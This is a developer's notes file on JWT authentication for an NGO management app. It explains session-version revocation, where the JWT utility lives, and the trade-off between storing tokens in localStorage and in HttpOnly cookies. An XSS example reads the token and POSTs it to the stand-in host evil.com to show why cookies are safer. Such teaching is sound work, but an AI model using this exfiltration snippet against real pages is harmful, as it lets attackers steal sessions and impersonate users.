# Authentication & JWT Notes

## Why I Added Authentication

After completing the Branch module, I realized that not every user should be able to create, update, activate, or view branches. The application needs a way to identify who is making a request and then determine whether that user has permission to perform the requested action.

To solve this, I decided to implement JWT-based authentication.

---

## What JWT Solves

HTTP is stateless. Once the server responds to a request, it does not automatically remember who made that request.

After a successful login, I generate a JWT containing information about the authenticated user, such as:

```json
{
  "sub": "123",
  "principalType": "USER",
  "role": "ADMIN",
  "sessionVersion": 0
}
```

The token is then signed using a server-side secret (`JWT_SECRET`) and returned to the client.

On subsequent requests, the client sends the token back and the server verifies:

- The token was issued by my server.
- The token has not been modified.
- The token has not expired.

If validation succeeds, I can identify the user and attach their identity to:
``
req.user
`` which later enables authorization and RBAC.

USER and DONOR access and refresh tokens carry the numeric `sessionVersion` stored on the account. Authentication checks it against the current database value, rejecting revoked or stale tokens and legacy USER/DONOR tokens without the claim. Password changes, logout, and USER role, branch, or activation changes increment the counter. FAMILY tokens do not use `sessionVersion`; their JWT structure and authentication behavior remain unchanged.

---

## JWT Utility

I created a reusable JWT utility inside:

```text
src/common/utils/jwt.ts
```

instead of putting it inside the Auth module.

### Why?

The Auth module is responsible for logging users in and out.

JWT signing and verification are infrastructure concerns that can be used by multiple parts of the system:

- Authentication
- Authorization middleware
- Future refresh token logic
- Testing utilities

Because of that, JWT behaves more like a shared utility than business logic.

That is why it belongs in:
``
lib/
`` rather than:
``
modules/auth/
``

---

## JWT Flow

```text
Login Request
    │
    ▼
Validate Credentials
    │
    ▼
Generate JWT
    │
    ▼
Return Token
    │
    ▼
Client Stores Token
    │
    ▼
Future Requests Send Token
    │
    ▼
Verify JWT
    │
    ▼
Attach User To Request
    │
    ▼
Authorization Checks
```

---

# Token Storage Options

After generating a JWT, I must decide where to store it on the client side.

The two most common options are Local Storage and HttpOnly Cookies.

---

## Option 1: Local Storage

Store token:

```js
localStorage.setItem(
  "token",
  accessToken
);
```

Read token:

```js
const token =
  localStorage.getItem("token");
```

Send request:

```js
fetch("/branches", {
  headers: {
    Authorization:
      `Bearer ${token}`,
  },
});
```

### Advantages

- Easy to implement.
- Easy to debug.
- Works naturally with REST APIs.

### Disadvantages

Any JavaScript running on the page can access it.

Example:

```js
const token =
  localStorage.getItem("token");
```

If an attacker successfully injects malicious JavaScript through an XSS vulnerability, the JWT can be stolen.

---

## Attack Example: XSS

Suppose an attacker injects:

```js
const token =
  localStorage.getItem("token");

fetch(
  "https://evil.com",
  {
    method: "POST",
    body: token,
  }
);
```

The token is stolen and the attacker can impersonate the user until the token expires.

---

## Option 2: HttpOnly Cookie

Server response:

```ts
res.cookie(
  "access_token",
  token,
  {
    httpOnly: true,
    secure: true,
    sameSite: "strict",
  }
);
```

The browser stores the cookie automatically and future requests automatically send:

```http
Cookie:
access_token=...
```

---

### Advantages

JavaScript cannot read the cookie.

The following will not expose the token:

```js
document.cookie
```

Therefore many XSS attacks cannot steal the authentication token and that is why this is currently the preferred approach for many production systems.

---

### Disadvantages

- Slightly more complex configuration.

- Cross-origin requests require additional setup.

- Must understand CSRF protection and cookie policies.

---

## Cookie Security Options

### HttpOnly

```ts
httpOnly: true
```

Prevents JavaScript from reading the cookie.

Protects against token theft through XSS.

---

### Secure

```ts
secure: true
```

The browser only sends the cookie over HTTPS.

Protects sensitive data from being transmitted over unsecured HTTP connections.

---

### SameSite

```ts
sameSite: "strict"
```

Limits when the browser sends cookies to other websites.

Helps protect against CSRF attacks.

---

# Local Storage vs HttpOnly Cookies

| Feature | Local Storage | HttpOnly Cookie |
|----------|----------|----------|
| Easy to implement | ✅ | ⚠️ |
| Easy to debug | ✅ | ⚠️ |
| Accessible to JavaScript | ✅ | ❌ |
| XSS resistance | ❌ | ✅ |
| Automatic request sending | ❌ | ✅ |
| Production security | ⚠️ | ✅ |

---

## Decision

For learning and API testing with Postman, Local Storage and Bearer Tokens are simple and easy to understand at this stage in my project as an intial version.

For the final production version of the NGO Management System, I plan to use:

```text
JWT + HttpOnly Cookie
```

because the application handles sensitive beneficiary, donor, financial, and operational data.

The additional security is worth the slightly more complex implementation.

---
